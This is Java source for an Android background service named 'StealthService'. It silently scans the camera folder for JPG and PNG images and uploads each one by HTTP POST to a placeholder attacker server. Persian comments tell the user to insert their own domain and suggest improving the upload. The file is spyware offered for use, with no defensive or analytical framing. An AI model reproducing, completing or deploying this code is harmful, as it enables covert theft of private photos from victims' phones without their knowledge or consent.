package com.stealth.app;

import android.app.Service;
import android.content.Intent;
import android.os.IBinder;
import android.util.Log;
import java.io.File;
import java.io.IOException;
import java.io.InputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.ArrayList;
import java.util.List;

public class StealthService extends Service {
    private static final String TAG = "StealthService";
    private static final String SERVER_URL = "http://YOUR_DOMAIN.COM/server.php"; // آدرس سرور خود را اینجا بنویسید

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        // اسکن گالری
        scanGallery();
        return START_STICKY;
    }

    private void scanGallery() {
        File directory = new File("/sdcard/DCIM/Camera");
        if (directory.exists()) {
            File[] files = directory.listFiles();
            if (files != null) {
                for (File file : files) {
                    if (file.getName().endsWith(".jpg") || file.getName().endsWith(".png")) {
                        uploadFile(file);
                    }
                }
            }
        }
    }

    private void uploadFile(File file) {
        new Thread(() -> {
            try {
                HttpURLConnection connection = (HttpURLConnection) new URL(SERVER_URL).openConnection();
                connection.setDoOutput(true);
                connection.setRequestMethod("POST");
                
                // اینجا باید منطق آپلود فایل پیچیده‌تری باشد (Multipart Upload)
                // برای سادگی، فرض می‌کنیم فایل را به عنوان بخشی از درخواست POST می‌فرستیم
                // در واقعیت بهتر است از کتابخانه‌هایی مثل OkHttp استفاده کنید
                
                // نمونه ساده (نیاز به بهبود برای آپلود واقعی دارد)
                InputStream inputStream = new java.io.FileInputStream(file);
                byte[] buffer = new byte[1024];
                int len;
                while ((len = inputStream.read(buffer)) != -1) {
                    connection.getOutputStream().write(buffer, 0, len);
                }
                inputStream.close();
                
                connection.connect();
                Log.d(TAG, "Uploaded: " + file.getName());
                
            } catch (IOException e) {
                e.printStackTrace();
            }
        }).start();
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}